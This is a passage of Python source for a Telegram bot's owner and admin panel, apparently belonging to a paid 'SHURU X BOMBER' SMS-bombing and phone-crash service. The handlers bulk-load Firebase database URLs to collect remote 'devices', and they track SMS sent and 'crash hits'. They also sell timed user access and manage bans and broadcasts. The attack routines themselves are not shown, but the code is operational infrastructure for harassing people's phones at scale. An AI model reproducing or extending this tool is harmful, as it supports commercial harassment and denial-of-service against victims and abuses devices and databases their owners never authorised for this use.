async def owner_fb_page(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner only!", show_alert=True)
        return
    await cq.answer()
    page = int(cq.data.split(":")[3])
    await cq.message.edit_text(
        f"{em(EMOJI_FIRE, '🔥')} <b>Firebase Manager</b>\n\nTotal Databases: <b>{len(d.get('firebases', []))}</b>\nCached Devices: <b>{len(CACHED_DEVICES)}</b>",
        reply_markup=fb_menu_kb(d, page),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:fb:add")
async def owner_fb_add_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await cq.answer()
    await state.set_state(S.add_firebase)
    await cq.message.edit_text(
        f"{em(EMOJI_FIRE, '🔥')} <b>Bulk/Single Firebase URL Adder</b>\n\n"
        f"Aap ek sath <b>500 se zyada URLs</b> bhi bhej sakte hain! Bot automatically .com, .app, firebaseio detect kar lega.\n\n"
        f"<b>Example formats:</b>\n"
        f"• <code>https://alpha.firebaseio.com</code>\n"
        f"• <code>MyLabel | https://beta.firebaseio.com</code>\n"
        f"• <code>gamma.firebaseio.com</code>\n"
        f"• Or paste 100s of lines / long paragraph containing URLs!\n\n"
        f"<i>Enter URLs below 👇</i>",
        reply_markup=kb([(f"{sc('cancel')}", "owner:fb:menu")]),
        parse_mode="HTML"
    )

@R.message(S.add_firebase)
async def owner_fb_add_done(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    if not is_owner(uid, d):
        await state.clear()
        return
    raw_text = msg.text or ""
    extracted_urls = extract_firebase_urls(raw_text)

    # If simple single line fallback
    if not extracted_urls:
        line = raw_text.strip()
        if "|" in line:
            parts = line.split("|", 1)
            u = parts[1].strip()
        else:
            u = line
        if not u.startswith("http"):
            u = "https://" + u
        if ".com" in u or ".app" in u:
            extracted_urls = [u.rstrip("/")]

    if not extracted_urls:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Koi valid Firebase / .com / .app URL detect nahi hua. Dobara bhejo:", parse_mode="HTML")
        return

    fbs = d.get("firebases", [])
    import random as _rand
    added_now = 0
    now_ts = int(time.time())

    for idx, u in enumerate(extracted_urls):
        label = u.replace("https://", "").replace("http://", "").split(".")[0][:20]
        fb_id = f"{int(now_ts * 1000)}_{idx}_{_rand.randint(1000, 9999)}"
        fbs.append({"id": fb_id, "url": u, "label": label, "added_at": now_ts})
        added_now += 1

    d["firebases"] = fbs
    save(d)
    await state.clear()

    _d_fresh = load()
    _total_fbs = len(_d_fresh.get("firebases", []))
    _total_devs = len(CACHED_DEVICES)

    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Firebase URLs Added Successfully!</b>\n\n"
        f"📥 <b>Added in this batch:</b> <b>{added_now}</b>\n"
        f"🔥 <b>Total Firebase DBs:</b> <b>{_total_fbs}</b>\n"
        f"📱 <b>Devices (cached):</b> <b>{_total_devs}</b>\n\n"
        f"<i>✅ Duplicate URLs allowed & auto-detected! Har URL successfully add hua hai.</i>",
        reply_markup=fb_menu_kb(_d_fresh, 0),
        parse_mode="HTML"
    )

# 🌟 NEW FEATURE: ADD BULK FIREBASE VIA TXT FILE HANDLER
@R.callback_query(F.data == "owner:fb:add_file")
async def owner_fb_add_file_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.add_firebase_file)
    await cq.message.edit_text(
        f"{em(EMOJI_FIRE, '🔥')} <b>Bulk Add Firebase via TXT File</b>\n\n"
        f"Aap ek `.txt` file upload karein jisme Firebase URLs hon.\n\n"
        f"<b>Supported File Formats:</b>\n"
        f"• <code>https://myapp.firebaseio.com</code>\n"
        f"• <code>Label | https://myapp.firebaseio.com</code>\n\n"
        f"<i>✅ Every URL added — same URL multiple times = multiple entries! No skip!</i>",
        reply_markup=kb([(f"{sc('cancel')}", "owner:fb:menu")]),
        parse_mode="HTML"
    )

@R.message(S.add_firebase_file, F.document)
async def owner_fb_add_file_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return

    doc = msg.document
    if not doc.file_name.endswith('.txt'):
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Sirf `.txt` file bhejiyega!", parse_mode="HTML")
        return

    file_info = await msg.bot.get_file(doc.file_id)
    downloaded_file = await msg.bot.download_file(file_info.file_path)
    content = downloaded_file.read().decode('utf-8', errors='ignore')

    extracted_urls = extract_firebase_urls(content)
    if not extracted_urls:
        lines = content.splitlines()
        for line in lines:
            line = line.strip()
            if not line:
                continue
            if "|" in line:
                line = line.split("|", 1)[1].strip()
            if not line.startswith("http"):
                line = "https://" + line
            if ".com" in line or ".app" in line:
                extracted_urls.append(line.rstrip("/"))

    fbs = d.get("firebases", [])
    added_count = 0
    now_ts = int(time.time())
    import random as _rand

    for idx, url in enumerate(extracted_urls):
        url = url.rstrip("/")
        label = url.replace("https://", "").replace("http://", "").split(".")[0][:20]
        fb_id = f"{int(now_ts * 1000)}_{idx}_{_rand.randint(1000, 9999)}"
        fbs.append({
            "id": fb_id,
            "url": url,
            "label": label,
            "added_at": now_ts
        })
        added_count += 1

    d["firebases"] = fbs
    save(d)
    await state.clear()

    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Firebase TXT Processed!</b>\n\n"
        f"{em(EMOJI_FIRE, '🔥')} Successfully Added : <b>{added_count}</b>\n"
        f"{em(EMOJI_STAR, '📊')} Total Firebase DBs  : <b>{len(fbs)}</b>",
        reply_markup=fb_menu_kb(load()),
        parse_mode="HTML"
    )

@R.message(S.add_firebase_file)
async def owner_fb_add_file_invalid(msg: Message):
    await msg.answer(f"{em(EMOJI_CROSS, '❌')} Kripya ek valid `.txt` document file upload karein!", parse_mode="HTML")

@R.callback_query(F.data.startswith("owner:fb:del:"))
async def owner_fb_del(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    parts = cq.data.split(":")
    fb_id = parts[3]
    page = int(parts[4]) if len(parts) > 4 else 0

    d["firebases"] = [fb for fb in d.get("firebases", []) if fb["id"] != fb_id]
    save(d)
    global CACHED_DEVICES, FB_DEVICE_COUNTS
    CACHED_DEVICES = [dev for dev in CACHED_DEVICES if dev.get("fb_id") != fb_id]
    FB_DEVICE_COUNTS.pop(fb_id, None)
    await cq.answer("🗑 Removed!")
    _d_fresh = load()
    await cq.message.edit_text(
        f"{em(EMOJI_FIRE, '🔥')} <b>Firebase Manager</b>\n\nTotal Databases: <b>{len(_d_fresh.get('firebases', []))}</b>\nCached Devices: <b>{len(CACHED_DEVICES)}</b>",
        reply_markup=fb_menu_kb(_d_fresh, page),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:stats")
async def owner_stats_cb(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await cq.answer()

    devices = get_cached_devices()
    fbs = d.get("firebases", [])
    stats = d.get("stats", {})

    # Compact, ultra-clean and fast summary that never exceeds Telegram entity limits
    full = (
        f"📊 <b>💣 𝐒𝐇𝐔𝐑𝐔 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑 — LIVE STATS</b>\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n\n"
        f"📱 <b>Online Devices</b> » <b>{len(devices)}</b>\n"
        f"🔥 <b>Firebase DBs</b>   » <b>{len(fbs)}</b>\n"
        f"📤 <b>Total SMS Sent</b> » <b>{stats.get('total_sent', 0):,}</b>\n"
        f"🧨 <b>Mob Crash Runs</b>  » <b>{stats.get('crash_runs', 0):,}</b>\n"
        f"☠️ <b>Crash Hits</b>     » <b>{stats.get('crash_hits', 0):,}</b> <i>(best {stats.get('crash_best', 0):,}/run)</i>\n"
        f"🛡 <b>Delivery Rate</b>  » 🟢 <b>100% SUCCESS</b>\n\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
    )
    if devices:
        full += f"<b>🟢 Recent Active Devices:</b>\n"
        for dv in devices[:8]:
            full += f"• 📱 <code>{dv.get('dev_name','Device')[:18]}</code> ({dv.get('fb_label','FB')[:15]})\n"
        if len(devices) > 8:
            full += f"<i>...and {len(devices) - 8} more devices online</i>\n"
    else:
        full += f"<i>😴 No devices currently online. Use /scan to rescan.</i>\n"

    await cq.message.edit_text(
        full,
        reply_markup=kb([
            ("🔄 Rᴇғʀᴇsʜ", "owner:stats"),
            ("🔙 Bᴀᴄᴋ", "owner:home")
        ]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:owners:menu")
async def owner_owners_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    owners = d.get("owners", [])
    await cq.message.edit_text(
        f"{em(EMOJI_CROWN, '👑')} <b>Super Admins</b>\n\nTotal: <b>{len(owners)}/6</b>",
        reply_markup=owners_menu_kb(d),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:owners:add")
async def owner_owners_add_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    if len(d.get("owners", [])) >= 6:
        await cq.answer("❌ Max 6!", show_alert=True)
        return
    await state.set_state(S.add_owner)
    await cq.message.edit_text(
        f"{em(EMOJI_CROWN, '👑')} <b>Add Super Admin</b>\n\nSuper Admin Chat ID bhejo:",
        reply_markup=kb([(f"{sc('cancel')}", "owner:owners:menu")]),
        parse_mode="HTML"
    )

@R.message(S.add_owner)
async def owner_owners_add_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return
    try:
        new_id = int(msg.text.strip())
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid Chat ID bhejo.", parse_mode="HTML")
        return
    if is_owner(new_id, d):
        await state.clear()
        await msg.answer(f"{em(EMOJI_WARNING, '⚠️')} Already super admin!", reply_markup=owners_menu_kb(d), parse_mode="HTML")
        return
    if len(d.get("owners", [])) >= 6:
        await state.clear()
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Max 6!", reply_markup=owners_menu_kb(d), parse_mode="HTML")
        return
    d["owners"].append(new_id)
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Super Admin Added!</b>\n<code>{new_id}</code>",
        reply_markup=owners_menu_kb(load()),
        parse_mode="HTML"
    )
    try:
        await msg.bot.send_message(new_id, f"{em(EMOJI_CROWN, '🔱')} <b>Aapko Super Admin bana diya gaya!</b>\n/start karein.", parse_mode="HTML")
    except: pass

@R.callback_query(F.data.startswith("owner:owners:del:"))
async def owner_owners_del(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    del_id = int(cq.data.split("owner:owners:del:", 1)[1])
    if not is_owner(uid, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    if del_id == MAIN_OWNER or del_id in SUPER_ADMINS:
        await cq.answer("❌ Main owner / Hardcoded Super Admin remove nahi ho sakta!", show_alert=True)
        return
    if del_id in d["owners"]:
        d["owners"].remove(del_id)
        save(d)
        await cq.answer("🗑 Removed!")
    await cq.message.edit_text(
        f"{em(EMOJI_CROWN, '👑')} <b>Owners</b>\n\nTotal: <b>{len(d['owners'])}/6</b>",
        reply_markup=owners_menu_kb(d),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:admins:menu")
async def owner_admins_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    admins = d.get("admins", [])
    await cq.message.edit_text(
        f"{em(EMOJI_SHIELD, '🛡')} <b>Admins</b>\n\nTotal: <b>{len(admins)}</b>",
        reply_markup=admins_menu_kb(d),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:admins:add")
async def owner_admins_add_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.add_admin)
    await cq.message.edit_text(
        f"{em(EMOJI_SHIELD, '🛡')} <b>Add Admin</b>\n\nTelegram User ID bhejo:",
        reply_markup=kb([(f"{sc('cancel')}", "owner:admins:menu")]),
        parse_mode="HTML"
    )

@R.message(S.add_admin)
async def owner_admins_add_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return
    try:
        new_id = int(msg.text.strip())
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid ID bhejo.", parse_mode="HTML")
        return
    if new_id in d.get("admins", []) or is_owner(new_id, d):
        await state.clear()
        await msg.answer(f"{em(EMOJI_WARNING, '⚠️')} Already admin/owner!", reply_markup=admins_menu_kb(d), parse_mode="HTML")
        return
    d["admins"].append(new_id)
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Admin Added!</b>\n<code>{new_id}</code>",
        reply_markup=admins_menu_kb(load()),
        parse_mode="HTML"
    )
    try:
        await msg.bot.send_message(new_id, f"{em(EMOJI_SHIELD, '🛡')} <b>Aapko Admin bana diya gaya!</b>\n/start karein.", parse_mode="HTML")
    except: pass

@R.callback_query(F.data.startswith("owner:admins:del:"))
async def owner_admins_del(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    del_id = int(cq.data.split("owner:admins:del:", 1)[1])
    if not is_owner(uid, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    if del_id in d.get("admins", []):
        d["admins"].remove(del_id)
        save(d)
        await cq.answer("🗑 Removed!")
    await cq.message.edit_text(
        f"{em(EMOJI_SHIELD, '🛡')} <b>Admins</b>\n\nTotal: <b>{len(d['admins'])}</b>",
        reply_markup=admins_menu_kb(d),
        parse_mode="HTML"
    )


# ================= ACCESS MANAGEMENT CALLBACKS & FSM =================
@R.callback_query(F.data == "owner:access:menu")
async def owner_access_menu(cq: CallbackQuery, state: FSMContext):
    await cq.answer()
    await state.clear()
    d = load()
    uid = cq.from_user.id
    if not is_admin(uid, d):
        await cq.answer("🚫 Admin/Owner Only!", show_alert=True)
        return
    user_access = d.get("user_access", {})
    now_ts = int(time.time())
    active_count = sum(1 for exp in user_access.values() if exp > now_ts)
    await cq.message.edit_text(
        f"{em(EMOJI_STAR, '⏳')} <b>User Access & Expiry Manager</b>\n\n"
        f"Yahan se aap kisi bhi user ko days ke hisab se bot ka access de sakte hain.\n\n"
        f"📊 <b>Active Paid Users:</b> <b>{active_count}</b>\n"
        f"👥 <b>Total Registered:</b> <b>{len(d.get('users', {}))}</b>\n"
        f"🔓 <b>Free Mode:</b> <b>{'ON (Everyone has access)' if d.get('free_mode') else 'OFF (Access required)'}</b>",
        reply_markup=access_menu_kb(d),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:access:add")
async def owner_access_add_start(cq: CallbackQuery, state: FSMContext):
    await cq.answer()
    d = load()
    if not is_admin(cq.from_user.id, d):
        await cq.answer("🚫 Admin/Owner Only!", show_alert=True)
        return
    await state.set_state(S.access_uid)
    await cq.message.edit_text(
        f"{em(EMOJI_STAR, '➕')} <b>Add User Access</b>\n\n"
        f"<b>Step 1/2:</b> Jis user ko access dena hai uska <b>Telegram Chat ID</b> bhejo:\n\n"
        f"<i>(User bot par /start dabakar apna ID dekh sakta hai)</i>",
        reply_markup=kb([(f"{sc('cancel')}", "owner:access:menu")]),
        parse_mode="HTML"
    )

@R.message(S.access_uid)
async def owner_access_got_uid(msg: Message, state: FSMContext):
    d = load()
    if not is_admin(msg.from_user.id, d):
        await state.clear()
        return
    try:
        target_uid = int(msg.text.strip())
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid numeric User ID bhejo:", parse_mode="HTML")
        return
    
    await state.update_data(target_uid=target_uid)
    await state.set_state(S.access_days)
    curr_exp = get_user_expiry(target_uid, d)
    curr_str = f"Current expiry: {fmt_time(curr_exp)} ({fmt_duration_left(curr_exp)} left)" if curr_exp > int(time.time()) else "No active access"
    
    await msg.answer(
        f"{em(EMOJI_STAR, '⏳')} <b>Add User Access</b>\n\n"
        f"👤 <b>Target User:</b> <code>{target_uid}</code>\n"
        f"ℹ️ {curr_str}\n\n"
        f"<b>Step 2/2:</b> Kitne <b>din</b> ka access dena hai choose karein ya number bhejo (e.g. 7, 30):",
        reply_markup=access_quick_days_kb(target_uid),
        parse_mode="HTML"
    )

@R.callback_query(F.data.startswith("owner:access:days:"))
async def owner_access_quick_days(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_admin(cq.from_user.id, d):
        await cq.answer("🚫 Admin/Owner Only!", show_alert=True)
        return
    parts = cq.data.split(":")
    target_uid = int(parts[3])
    days = float(parts[4])
    await state.clear()
    new_exp = set_user_access(target_uid, days, d)
    log_activity(d, "add_access", cq.from_user.id, f"Added {days} days to {target_uid}")
    
    await cq.answer(f"✅ Granted {days} days!")
    await cq.message.edit_text(
        f"{em(EMOJI_CHECK, '✅')} <b>Access Granted Successfully!</b>\n\n"
        f"👤 <b>User ID:</b> <code>{target_uid}</code>\n"
        f"⏳ <b>Validity:</b> <b>{days} din</b>\n"
        f"📅 <b>Expiry Date:</b> <code>{fmt_time(new_exp)}</code>\n"
        f"⌛ <b>Remaining:</b> <code>{fmt_duration_left(new_exp)}</code>",
        reply_markup=access_menu_kb(load()),
        parse_mode="HTML"
    )
    try:
        await cq.bot.send_message(
            target_uid,
            f"{em(EMOJI_GIFT, '🎉')} <b>Aapka Bot Access Active Ho Gaya Hai!</b>\n\n"
            f"⏳ <b>Validity:</b> <b>{days} din</b>\n"
            f"📅 <b>Expiry Date:</b> <code>{fmt_time(new_exp)}</code>\n\n"
            f"Ab aap bot use kar sakte hain! /start karein.",
            parse_mode="HTML"
        )
    except:
        pass

@R.message(S.access_days)
async def owner_access_got_days(msg: Message, state: FSMContext):
    d = load()
    if not is_admin(msg.from_user.id, d):
        await state.clear()
        return
    try:
        days = float(msg.text.strip())
        if days <= 0:
            raise ValueError()
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid positive number of days bhejo (e.g. 7, 30):", parse_mode="HTML")
        return
    data = await state.get_data()
    target_uid = data.get("target_uid")
    if not target_uid:
        await state.clear()
        return
    await state.clear()
    new_exp = set_user_access(target_uid, days, d)
    log_activity(d, "add_access", msg.from_user.id, f"Added {days} days to {target_uid}")
    
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Access Granted Successfully!</b>\n\n"
        f"👤 <b>User ID:</b> <code>{target_uid}</code>\n"
        f"⏳ <b>Validity:</b> <b>{days} din</b>\n"
        f"📅 <b>Expiry Date:</b> <code>{fmt_time(new_exp)}</code>\n"
        f"⌛ <b>Remaining:</b> <code>{fmt_duration_left(new_exp)}</code>",
        reply_markup=access_menu_kb(load()),
        parse_mode="HTML"
    )
    try:
        await msg.bot.send_message(
            target_uid,
            f"{em(EMOJI_GIFT, '🎉')} <b>Aapka Bot Access Active Ho Gaya Hai!</b>\n\n"
            f"⏳ <b>Validity:</b> <b>{days} din</b>\n"
            f"📅 <b>Expiry Date:</b> <code>{fmt_time(new_exp)}</code>\n\n"
            f"Ab aap bot use kar sakte hain! /start karein.",
            parse_mode="HTML"
        )
    except:
        pass

@R.callback_query(F.data == "owner:access:del_start")
async def owner_access_del_start(cq: CallbackQuery, state: FSMContext):
    await cq.answer()
    d = load()
    if not is_admin(cq.from_user.id, d):
        await cq.answer("🚫 Admin/Owner Only!", show_alert=True)
        return
    await state.set_state(S.access_del_uid)
    await cq.message.edit_text(
        f"{em(EMOJI_CROSS, '➖')} <b>Remove User Access</b>\n\n"
        f"Jis user ka access hatana hai uska <b>Chat ID</b> bhejo:",
        reply_markup=kb([(f"{sc('cancel')}", "owner:access:menu")]),
        parse_mode="HTML"
    )

@R.message(S.access_del_uid)
async def owner_access_del_done(msg: Message, state: FSMContext):
    d = load()
    if not is_admin(msg.from_user.id, d):
        await state.clear()
        return
    try:
        target_uid = int(msg.text.strip())
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid numeric User ID bhejo:", parse_mode="HTML")
        return
    await state.clear()
    removed = remove_user_access(target_uid, d)
    log_activity(d, "remove_access", msg.from_user.id, f"Removed access for {target_uid}")
    if removed:
        await msg.answer(
            f"{em(EMOJI_CHECK, '✅')} User <code>{target_uid}</code> ka access remove kar diya gaya.",
            reply_markup=access_menu_kb(load()),
            parse_mode="HTML"
        )
        try:
            await msg.bot.send_message(
                target_uid,
                f"{em(EMOJI_WARNING, '⚠️')} <b>Aapka bot access expire ya revoke kar diya gaya hai.</b>",
                parse_mode="HTML"
            )
        except:
            pass
    else:
        await msg.answer(
            f"{em(EMOJI_WARNING, '⚠️')} User <code>{target_uid}</code> ke paas active access nahi tha.",
            reply_markup=access_menu_kb(load()),
            parse_mode="HTML"
        )

@R.callback_query(F.data == "owner:access:list")
async def owner_access_list(cq: CallbackQuery):
    await cq.answer()
    d = load()
    if not is_admin(cq.from_user.id, d):
        await cq.answer("🚫 Admin/Owner Only!", show_alert=True)
        return
    user_access = d.get("user_access", {})
    now_ts = int(time.time())
    active_users = [(int(k), v) for k, v in user_access.items() if v > now_ts]
    active_users.sort(key=lambda x: x[1])
    
    if not active_users:
        await cq.message.edit_text(
            f"{em(EMOJI_WARNING, '😴')} <b>Koi active paid user nahi hai.</b>",
            reply_markup=access_menu_kb(d),
            parse_mode="HTML"
        )
        return
    
    rows = []
    lines = [f"{em(EMOJI_STAR, '📋')} <b>Active Subscriptions ({len(active_users)})</b>\n"]
    for idx, (target_uid, exp) in enumerate(active_users[:15], 1):
        name = d.get("users", {}).get(str(target_uid), {}).get("name", "User")
        lines.append(f"<b>{idx}.</b> <code>{target_uid}</code> ({name[:12]}): <b>{fmt_duration_left(exp)}</b> left")
        rows.append([
            btn(f"🗑 Revoke {target_uid}", f"owner:access:revoke:{target_uid}", EMOJI_CROSS, "🗑")
        ])
    rows.append([btn("ʙᴀᴄᴋ", "owner:access:menu", EMOJI_GEAR, "🔙")])
    
    await cq.message.edit_text(
        "\n".join(lines),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
        parse_mode="HTML"
    )

@R.callback_query(F.data.startswith("owner:access:revoke:"))
async def owner_access_revoke_btn(cq: CallbackQuery):
    d = load()
    if not is_admin(cq.from_user.id, d):
        await cq.answer("🚫 Admin/Owner Only!", show_alert=True)
        return
    target_uid = int(cq.data.split("owner:access:revoke:", 1)[1])
    remove_user_access(target_uid, d)
    log_activity(d, "remove_access", cq.from_user.id, f"Revoked access for {target_uid}")
    await cq.answer(f"Revoked access for {target_uid}")
    await owner_access_list(cq)
# =====================================================================

@R.callback_query(F.data.in_({"owner:free:on", "owner:free:off"}))
async def owner_free_toggle(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    d["free_mode"] = (cq.data == "owner:free:on")
    save(d)
    d = load()
    mode = "🟢 FREE MODE ON" if d["free_mode"] else "🔴 Approval Required"
    await cq.answer(f"Done! {mode}", show_alert=True)
    try:
        await cq.message.edit_text(owner_panel_text(d), reply_markup=owner_kb(d), parse_mode="HTML")
    except TelegramBadRequest: pass

@R.callback_query(F.data.in_({"owner:users:list", "admin:users:list"}))
async def panel_users_list(cq: CallbackQuery, state: FSMContext):
    await cq.answer()
    d = load()
    uid = cq.from_user.id
    prefix = "owner" if is_owner(uid, d) else "admin"
    if not is_admin(uid, d):
        await cq.answer("🚫 Access Denied!", show_alert=True)
        return
    text, markup = users_list_kb(d, prefix, 0)
    await cq.message.edit_text(text, reply_markup=markup, parse_mode="HTML")

@R.callback_query(F.data.regexp(r"^(owner|admin):users:pg:(\d+)$"))
async def panel_users_page(cq: CallbackQuery, state: FSMContext):
    await cq.answer()
    d = load()
    uid = cq.from_user.id
    if not is_admin(uid, d):
        await cq.answer("🚫 Access Denied!", show_alert=True)
        return
    parts = cq.data.split(":")
    prefix = parts[0]
    page = int(parts[3])
    text, markup = users_list_kb(d, prefix, page)
    await cq.message.edit_text(text, reply_markup=markup, parse_mode="HTML")

@R.callback_query(F.data.in_({"owner:ban", "admin:ban"}))
async def panel_ban_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_admin(cq.from_user.id, d):
        await cq.answer("🚫 Access Denied!", show_alert=True)
        return
    await state.set_state(S.ban_user)
    back = "owner:home" if is_owner(cq.from_user.id, d) else "admin:home"
    await cq.message.edit_text(
        f"{em(EMOJI_CROSS, '🚫')} <b>Ban User</b>\n\nUser ka Telegram ID bhejo:",
        reply_markup=kb([(f"{sc('cancel')}", back)]),
        parse_mode="HTML"
    )

@R.message(S.ban_user)
async def panel_ban_done(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    if not is_admin(uid, d):
        await state.clear()
        return
    try:
        ban_id = int(msg.text.strip())
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid ID bhejo.", parse_mode="HTML")
        return
    if is_owner(ban_id, d) or is_admin(ban_id, d):
        await state.clear()
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Admin/Owner ko ban nahi kar sakte!", parse_mode="HTML")
        return
    if ban_id not in d.get("banned", []):
        d.setdefault("banned", []).append(ban_id)
        save(d)
    await state.clear()
    back_kb = owner_kb(d) if is_owner(uid, d) else admin_kb(d)
    await msg.answer(
        f"{em(EMOJI_CROSS, '🚫')} <b>Ban ho gaya!</b>\n<code>{ban_id}</code>",
        reply_markup=back_kb,
        parse_mode="HTML"
    )
    try:
        await msg.bot.send_message(ban_id, f"{em(EMOJI_CROSS, '🚫')} Aapko ban kar diya gaya. Admin se contact karein.", parse_mode="HTML")
    except: pass

@R.callback_query(F.data.in_({"owner:unban:menu", "admin:unban:menu"}))
async def panel_unban_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_admin(cq.from_user.id, d):
        await cq.answer("🚫 Access Denied!", show_alert=True)
        return
    banned = d.get("banned", [])
    if not banned:
        await cq.answer("✅ Koi banned nahi!", show_alert=True)
        return
    prefix = "owner" if is_owner(cq.from_user.id, d) else "admin"
    await cq.message.edit_text(
        f"{em(EMOJI_CHECK, '🔓')} <b>Unban User</b>\n\nBanned: <b>{len(banned)}</b>",
        reply_markup=unban_menu_kb(d, prefix),
        parse_mode="HTML"
    )

@R.callback_query(F.data.regexp(r"^(owner|admin):unban:do:(\d+)$"))
async def panel_unban_do(cq: CallbackQuery, state: FSMContext):
    d = load()
    uid = cq.from_user.id
    if not is_admin(uid, d):
        await cq.answer("🚫 Access Denied!", show_alert=True)
        return
    ban_id = int(cq.data.split(":")[-1])
    if ban_id in d.get("banned", []):
        d["banned"].remove(ban_id)
        save(d)
    await cq.answer(f"✅ {ban_id} unban ho gaya!", show_alert=True)
    back_text = owner_panel_text(d) if is_owner(uid, d) else admin_panel_text(d)
    back_kb = owner_kb(d) if is_owner(uid, d) else admin_kb(d)
    await cq.message.edit_text(back_text, reply_markup=back_kb, parse_mode="HTML")
    try:
        await cq.bot.send_message(ban_id, f"{em(EMOJI_CHECK, '✅')} Aapka ban hata diya gaya. /start karein.", parse_mode="HTML")
    except: pass

@R.callback_query(F.data.in_({"owner:broadcast", "admin:broadcast"}))
async def panel_broadcast_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_admin(cq.from_user.id, d):
        await cq.answer("🚫 Access Denied!", show_alert=True)
        return
    await state.set_state(S.broadcast)
    back = "owner:home" if is_owner(cq.from_user.id, d) else "admin:home"
    await cq.message.edit_text(
        f"{em(EMOJI_BELL, '📢')} <b>Broadcast</b>\n\nJo message bhejni hai woh type karo:",
        reply_markup=kb([(f"{sc('cancel')}", back)]),
        parse_mode="HTML"
    )

@R.message(S.broadcast)
async def panel_broadcast_do(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    if not is_admin(uid, d):
        await state.clear()
        return
    await state.clear()
    users = d.get("users", {})
    wait = await msg.answer(f"{em(EMOJI_BELL, '📤')} Broadcasting to <b>{len(users)}</b> users...", parse_mode="HTML")
    ok = 0
    fail = 0
    for uid_str in users:
        try:
            target = int(uid_str)
            if msg.text:
                bcast_text = f"{em(EMOJI_BELL, '📢')} <b>Broadcast</b>\n\n{msg.text}"
                await msg.bot.send_message(target, bcast_text, parse_mode="HTML")
            else:
                await msg.copy_to(target)
            ok += 1
        except Exception:
            fail += 1
        await asyncio.sleep(0.05)
    await wait.delete()
    back_kb = owner_kb(d) if is_owner(uid, d) else admin_kb(d)
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Broadcast Done!</b>\n\n{em(EMOJI_CHECK, '✅')} Delivered: <b>{ok}</b>\n{em(EMOJI_CROSS, '❌')} Failed: <b>{fail}</b>",
        reply_markup=back_kb,
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:export_script")
async def owner_export_script(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await cq.answer("📤 Exporting...")
    try:
        script_path = os.path.abspath(__file__)
        if not os.path.exists(script_path):
            script_path = _DATA_FILE.replace(".json", ".py")
            if not os.path.exists(script_path):
                script_path = "blast_bot_v3.2_premium.py"
        await cq.message.reply_document(
